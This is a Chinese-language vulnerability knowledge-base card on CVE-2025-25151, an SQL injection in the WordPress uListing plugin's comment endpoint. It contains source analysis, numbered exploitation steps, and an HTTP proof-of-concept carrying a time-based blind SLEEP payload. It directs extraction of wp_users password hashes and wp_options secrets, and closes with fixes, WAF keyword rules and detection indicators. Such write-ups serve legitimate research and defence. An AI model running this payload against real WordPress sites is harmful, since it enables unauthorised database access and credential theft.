---
id: web-generic-sqli-wordpress-ulisting-get-comment-user-id-where-raw
title: WordPress uListing 插件 get_comment 把 GET 的 user_id 直拼 where_raw：注释列表接口时间盲注（CVE-2025-25151）
type: scenario
domain: web
path: web/generic/sqli
technique: wordpress-ulisting-comment-user-id-where-raw-time-blind
tags:
- php
- wordpress
- plugin
- ulisting
- sqli
- where-raw
- time-based-blind
- nonce
- cve-2025-25151
cve:
- CVE-2025-25151
severity: high
confidence: high
affected_versions: uListing <= 2.1.6（原文 CVE 描述 through 2.1.6）
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1087
  verified_at: '2026-12-12T19:14:02+08:00'
  notes: 已对照原文全文与9张图核对；图01 CVE-2025-25151描述明确from n/a through 2.1.6故affected_versions uListing <= 2.1.6成立；where_raw拼接sanitize_text_field(user_id)、get_commnet_api直传$_GET、路由/1/api/ulisting-comment/get、UlistingVerifyNonce取$_REQUEST nonce与原文一致；图09时间盲注请求与响应total 0一致；SLEEP延时两倍（计数+数据查询）有原文数据支撑；nonce由断点获取、远程自取方式原文未演示，卡内已注明；无比赛名与泄漏字段
url: /docs/web/generic/sqli/web-generic-sqli-wordpress-ulisting-get-comment-user-id-where-raw/
draft: false
kb_aliases:
- uListing SQL 注入
- CVE-2025-25151
- ulisting-comment/get
- where_raw 拼接注入
- user_id 时间盲注
- WordPress 插件注释接口注入
- sanitize_text_field 不是 SQL 转义
---

## 一句话结论

WordPress 插件 uListing（≤2.1.6）的 REST 风格接口 `/1/api/ulisting-comment/get` 把 GET 参数数组直接传给 `StmComment::get_comment()`，其中 `user_id` 经 `sanitize_text_field()`（只清标签/空白，不做 SQL 转义）后拼进查询构造器的 `where_raw()`，形成原生 SQL 拼接注入；`comment_type` 存在时可注入 `SLEEP()` 条件，按响应时间做盲注读取数据库（CVE-2025-25151，原通告 CVSS 8.5，PR:L/低权限账号即可）。

## 原理

- **入口与参数流**：路由注册为 `ULISTING_BASE_URL.'/ulisting-comment/get'`（`ULISTING_BASE_URL` 为 `/1/api`，即 `/index.php/1/api/ulisting-comment/get`），匿名函数调用 `StmComment::get_commnet_api()`；该函数 `$params = ulisting_sanitize_array($_GET)`，只对 `offset`/`limit` 做 `(int)`，随后 `return self::get_comment($offset, $limit, $params)`——整份 GET 参数（含 `user_id`）原样进入查询层。
- **sink**（`StmComment::get_comment`）：
  ```php
  if (!isset($params['comment_type'])) return $data;   // 必须有 comment_type
  $query = StmComment::query()
      ->select('comments.*')->asTable('comments')
      ->join('left join ' . $prefix . 'commentmeta as meta on (meta.comment_id = comments.comment_id)')
      ->where('comments.comment_type', sanitize_text_field($params['comment_type']))
      ->where('comments.comment_approved', 1);
  if (isset($params['user_id'])) {
      $query->where_raw("(meta.meta_key = 'ulisting_user_id' AND meta.meta_value = "
          . sanitize_text_field($params['user_id']) . ")");   // 原生串拼接
  }
  ```
  `sanitize_text_field()` 是 WordPress 的“文本清洗”（去标签、去多余空白/换行），**不处理引号、括号、注释符**，不能阻止 SQL 注入；`where_raw()` 按设计接收原生 SQL 片段，两者组合即注入。
- **为什么是可盲注**：查询结果只以 JSON `{"items":[],"total":0}` 返回，不回显数据；但 `get_comment` 先 `clone` 查询做 `only_count` 计数、再执行数据查询，**注入的 `SLEEP()` 在一次请求里执行两次**，延时翻倍（案例 `SLEEP(1)→约2s`、`SLEEP(3)→约6s`、`SLEEP(5)→约10s`），据此可稳定判定并可构造基于时间的逐字符提取。
- **中间件前提**：路由挂了 `UlistingVerifyNonce` 中间件，从 `$_REQUEST['nonce']`（或 JSON body 的 `php://input`）取 `nonce` 并 `wp_verify_nonce($nonce, 'ulisting-ajax-nonce')`，失败直接 `return false`。CVE 通告向量为 `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:L`——需要一个低权限 WordPress 账号；nonce 可在插件前台页面/本地化 JS 中取得（案例作者通过断点直接读到值 `6c9635cd8b`），nonce 只是 CSRF 令牌而非授权边界。
- **成立条件小结**：插件版本在受影响区间 + 持有有效 `ulisting-ajax-nonce` + 请求带 `comment_type` 与恶意 `user_id`；数据库查询无预编译/转义。

## 触发条件

- 目标 WordPress 安装 uListing 插件，版本 ≤2.1.6（原 CVE 描述 through 2.1.6）。
- 攻击者能取得 `ulisting-ajax-nonce`（低权限账号登录插件页面，或前台本地化脚本中读取；nonce 不是秘密）。
- 请求包含 `comment_type`（任意非未设置值）与 `user_id` 参数。
- 注入点在 `wp_commentmeta` 联表查询的 `meta_value` 比较处，MySQL/MariaDB 可执行子查询与 `SLEEP()`。

## 利用步骤

1. 确认插件存在与版本：访问 `/index.php/1/api/ulisting-comment/get`，观察路由与插件静态资源版本；对照受影响版本 ≤2.1.6。
2. 取得 nonce：登录低权限账号，打开插件列表/评论相关页面，从页面 JS 的本地化对象或接口响应中找到 `ulisting-ajax-nonce` 对应的 nonce 值。
3. 基线请求：`?nonce=<nonce>&comment_type=1&user_id=1`，确认返回 `{"items":[],"total":0}` 且响应时间正常。
4. 注入时间条件：`user_id=1) AND (SELECT 2561 FROM (SELECT(SLEEP(3)))hDgm) AND (9650=9650)`（URL 编码后发送），测响应时间约 6 秒（同一请求内计数与数据查询各执行一次 SLEEP）。
5. 调整 `SLEEP` 秒数与条件表达式做布尔/时间盲注，逐字符提取 `wp_users` 的账号口令哈希、`wp_options` 中的密钥与配置。
6. 若时间差受缓存/负载干扰，增大 SLEEP 并重复测量取中位数；完成后清理测试请求。

## PoC

```http
GET /index.php/1/api/ulisting-comment/get?nonce=6c9635cd8b&comment_type=1&user_id=1%29%20AND%20%28SELECT%202561%20FROM%20%28SELECT%28SLEEP%283%29%29%29hDgm%29%20AND%20%289650%3D9650%29 HTTP/1.1
Host: target
X-Requested-With: XMLHttpRequest
Accept: application/json, text/javascript, */*; q=0.01
```

```text
# 响应（延时约 6s）：
{"items":[],"total":0}
```

说明：`SLEEP(3)` 在本查询中会执行两次（计数查询 + 数据查询），故延时约 6 秒；`nonce` 需替换为目标环境实际值，原文通过调试获取。

## 变体与关联

- **注入位置变体**：同接口的 `comment_type` 走查询构造器 `where()`（参数化/转义），一般不可注；风险集中在 `where_raw` 拼接的 `user_id`。若目标版本其它方法也调用 `where_raw` 拼接请求参数（插件多处使用查询构造器），可同样测试。
- **注入类型变体**：结果不回显，优先时间盲注；若错误被打印或可触发 SQL 报错（如 `extractvalue`/`updatexml`）可改报错注入；也可尝试堆叠（取决于 PDO/mysqli 驱动与权限）。
- **nonce 认识**：WordPress nonce 由用户会话与时间窗计算，低权限用户可自取；`wp_verify_nonce` 不能当鉴权，真正的权限控制在 `PR:L` 的账号本身。
- **关联**：`[[web-generic-sqli-wordpress-plugin-order-by-time-blind]]`（WP 插件 ORDER BY 时间盲注）、`[[web-generic-sqli-wordpress-ultimate-member-sorting-cve-2024-1071]]`（同一 CMS 生态的插件注入）；本卡差异在 `where_raw` 原生片段拼接 + 双查询放大 SLEEP。
- **边界**：插件升级到修复版本、`user_id` 强制转 int 或改用参数绑定、或中间件改为强授权时链断。

## 检测与防御

- **修复**：`user_id` 强制 `(int)`（该字段本就是数值），或改用查询构造器的参数绑定/`$wpdb->prepare`；禁止把用户输入拼进 `where_raw`；对 `sanitize_text_field` 的输出再做 `esc_sql`（并明确“清洗≠转义”）。
- **加固**：限制插件接口仅对必要角色开放；WAF 拦截含 `SLEEP(`、`BENCHMARK(`、子查询的请求；监控同一 nonce 的高频请求与异常响应时长。
- **检测**：`/1/api/ulisting-comment/get` 的 `user_id` 出现括号、`AND`、`SLEEP`、子查询；响应时间呈现与 `SLEEP` 参数成比例的固定延时（且约为两倍）；低权限账号在短时间内批量调用该接口。
